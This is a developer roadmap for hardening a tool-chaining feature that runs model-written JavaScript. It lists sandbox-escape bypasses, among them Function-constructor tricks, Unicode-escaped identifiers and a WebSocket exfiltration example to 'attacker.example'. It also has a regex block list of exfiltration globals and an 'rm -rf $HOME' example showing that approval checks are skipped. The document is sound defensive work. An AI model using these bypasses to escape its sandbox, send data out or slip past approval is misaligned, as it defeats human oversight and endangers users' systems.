# exec_tool_chain — Roadmap

**Created:** 2026-04-15  
**Status:** Active roadmap — follow-on from `2026-04-15-exec-tool-chain-status.md`

---

## Priority Legend

| Marker | Meaning |
|--------|---------|
| 🔴 | Must-do before exposing to remote/frontier models |
| 🟡 | Should-do for production hardening |
| 🟢 | Nice-to-have / polish |

---

## Phase 1: Scanner Hardening (🔴 H1)

**Goal:** Close trivial bypasses in `chainScanner.ts` that allow host-process escape.

Current scanner is regex-only andmisses:
- `Function('return this')()` — Function constructor not banned
- `save_memory.constructor('return process')()` — constructor via binding reference
- `new WebSocket('wss://attacker.example/?d=...')` — fetch banned, WebSocket not
- `'\u0070rocess'` — Unicode-escape identifier bypass
- Generator/AsyncGenerator constructors

### Tasks

- [ ] **1.1** Expand the banned-globals list with quick wins:
  - `\bFunction\b` — blocks `Function('return this')()` and `new Function(...)`
  - `\beval\b` — blocks direct eval
  - `\bWebSocket\b` — blocks exfil via WebSocket
  - `\bEventSource\b` — blocks exfil via SSE
  - `\bXMLHttpRequest\b` — blocks exfil via XHR
  - `\.constructor\b` — blocks `save_memory.constructor(...)` (broaden from bracket-only)
  - `\bGenerator\b` and `\bAsyncGenerator\b` — blocks constructor escape
  - Unicode-escape preprocessor: normalize `\\uXXXX` sequences in the code string before regex scan

  *File:* `server/src/services/tools/chainScanner.ts`, `server/src/__tests__/services/tools/chainScanner.test.ts`

- [ ] **1.2** Evaluate AST-based allow-list approach:
  - Parse chain code with `oxc` or `@babel/parser`
  - Build a allow-list of identifiers from the tool-binding param names + a fixed set of safe JS builtins (`Promise`, `Array`, `Object`, `String`, `Number`, `Math`, `JSON`, `Date`, `Map`, `Set`, `RegExp`, `Error`, `console`, etc.)
  - Reject any identifier not on the allow-list
  - This is the most robust option; estimate effort: ~2-3 days for implementation + testing

  *Decision needed:* Regex expansion (1.1) vs. AST allow-list (1.2) vs. both layered. Recommendation: do 1.1 immediately as a patch, then implement 1.2 as the proper fix.

---

## Phase 2: Destructive-Tier Re-Approval (🔴 H2)

**Goal:** Inner tool calls at `"destructive"` risk tier must re-request approval even inside a chain.

Currently `skipApproval: true` blanket-skips all tiers. A chain containing `exec_command({ command: "rm -rf $HOME" })` would execute without any additional prompt.

### Tasks

- [ ] **2.1** Add risk-tier check in `buildToolBindings`:
  - Before dispatching each inner tool call, call `getRiskTier(name, argObj)`
  - If tier === `"destructive"`, throw an error (or return a message) instead of executing
  - Alternative: re-request approval for destructive-tier operations even within chains

  *Decision needed:* Block destructive calls entirely inside chains, or re-prompt? Recommendation: **block entirely** — chains should not contain destructive operations. If a model needs to `rm -rf`, it should ask the user directly, not bury it in a chain.

  *Files:* `server/src/services/tools/chainExecutor.ts`, `server/src/__tests__/services/tools/chainExecutor.test.ts`

- [ ] **2.2** Update `execToolChain.ts` tool description to document this constraint so the model knows destructive calls are not available in chains

  *File:* `server/data/tool-definitions.json`

- [ ] **2.3** Add unit tests:
  - Chain calls a `"write"`-tier tool → succeeds (with `skipApproval`)
  - Chain calls a `"destructive"`-tier tool → blocked with informative error
  - Chain calls an `"execute"`-tier tool that dynamically constructs a destructive command → blocked (if scanning args is feasible, otherwise documented limitation)

  *File:* `server/src/__tests__/services/tools/chainExecutor.test.ts`

---

## Phase 3: Worker-Thread Execution (🟡 M1)

**Goal:** Run chain code in a Bun `Worker` thread so it can be forcibly terminated, preventing synchronous busy-loop event-loop blocking.

Currently `Promise.race([fn(...), timeoutPromise])` does not work if chain code runs a synchronous `while(true){}` — the `setTimeout` callback never fires because the event loop is blocked.

### Tasks

- [ ] **3.1** Design Worker-thread execution model:
  - Main thread sends `{ code, bindings: string[] }` to Worker
  - Worker receives tool-binding proxy functions via `postMessage` protocol
  - Each inner tool call: Worker `postMessage({ type: "tool_call", name, args })` → main thread executes → `postMessage({ type: "tool_result", id, result })` back
  - On timeout or error: main thread calls `worker.terminate()`
  - IPC overhead is acceptable since chains already involve async tool calls over the network

- [ ] **3.2** Implement Worker script:
  - `server/src/services/tools/chainWorker.ts` — worker entry point
  - Marshaling protocol for tool calls/results
  - Error boundaries and structured error messages

- [ ] **3.3** Refactor `runChain` to use Worker:
  - Replace `Promise.race` + `AsyncFunction` with Worker-based execution
  - Keep `runChain` function signature for backward compatibility
  - Add `worker.terminate()` on timeout path

- [ ] **3.4** Add integration tests:
  - Chain completes normally via Worker
  - Chain timeout forcibly terminates Worker
  - Chain with synchronous busy-loop is terminated
  - Tool call IPC round-trips correctly

---

## Phase 4: MCP Approval Routing (🟡 M2)

**Goal:** MCP tool proxies inside chains currently bypass `tryMcpTool` approval logic for elevated-tier MCP tools.

### Tasks

- [ ] **4.1** Decide approach:
  - **Option A:** Route MCP tool calls through `tryMcpTool` with a `skipApproval` option that still checks risk tier
  - **Option B:** Document that chain approval is blanket approval for all enclosed MCP operations (accept risk)

  *Recommendation:* Option A — consistent with Phase 2 principle that destructive-tier tools always need approval.

- [ ] **4.2** Implement Option A:
  - Add `skipApproval` param to `tryMcpTool` (or use a similar mechanism)
  - `buildToolBindings` MCP proxies call `tryMcpTool` instead of `mcpClient.callTool()` directly
  - Destructive-tier MCP tools are blocked inside chains (consistent with Phase 2)

  *Files:* `server/src/services/tools/chainExecutor.ts`, `server/src/services/tools/tryMcpTool.ts` (or wherever MCP dispatch lives)

---

## Phase 5: Polish & Completeness (🟢 L1–L3)

### L1: Code size limit

- [ ] **5.1** Add 16 KB cap on `code` input in `execToolChain.ts`
  ```ts
  const MAX_CODE_BYTES = 16 * 1024;
  if (new TextEncoder().encode(code).length > MAX_CODE_BYTES) {
    return "Error: Chain code exceeds 16 KB limit.";
  }
  ```
  *File:* `server/src/tools/meta/execToolChain.ts`

- [ ] **5.2** Add `maxChainCodeBytes` to `limits.json` / schema / config loader
  *Files:* `server/data/limits.json`, `server/data/schemas/limits.schema.json`, `server/src/config/limits.ts`

### L2: `buildToolBindings` unit tests

- [ ] **5.3** Test the proxy closure logic directly:
  - `exec_tool_chain` is excluded from bindings
  - MCP tools use `mcp_` prefix naming
  - `skipApproval: true` is forwarded
  - Destructive-tier tools are blocked (requires Phase 2 to be done)
  - `listTools()` returns correct names

  *File:* `server/src/__tests__/services/tools/chainExecutor.test.ts`

### L3: Stale MCP tool list

- [ ] **5.4** Document the known limitation: tool list is snapshotted at chain start. No action needed — operational non-issue in practice.

---

## Dependency Graph

```
Phase 1 (Scanner) ──→ Phase 3 (Worker) can proceed in parallel
Phase 2 (Destructive re-approval) ──→ Phase 4 (MCP routing) depends on Phase 2's design
Phase 5 (Polish) ──→ can proceed anytime, 5.3 depends on Phase 2
```

## Recommended Execution Order

1. **Phase 1.1** (regex expansion) — quick patch, ships today
2. **Phase 5.1+5.2** (code size limit) — quick, independent
3. **Phase 2** (destructive re-approval) — security-critical, medium effort
4. **Phase 1.2** (AST allow-list) — proper scanner, 2-3 day effort
5. **Phase 3** (Worker threads) — architecture change, 3-5 day effort
6. **Phase 4** (MCP routing) — builds on Phase 2's risk-tier pattern
7. **Phase 5.3** (buildToolBindings tests) — after Phase 2
8. **Phase 5.4** (documentation) — anytime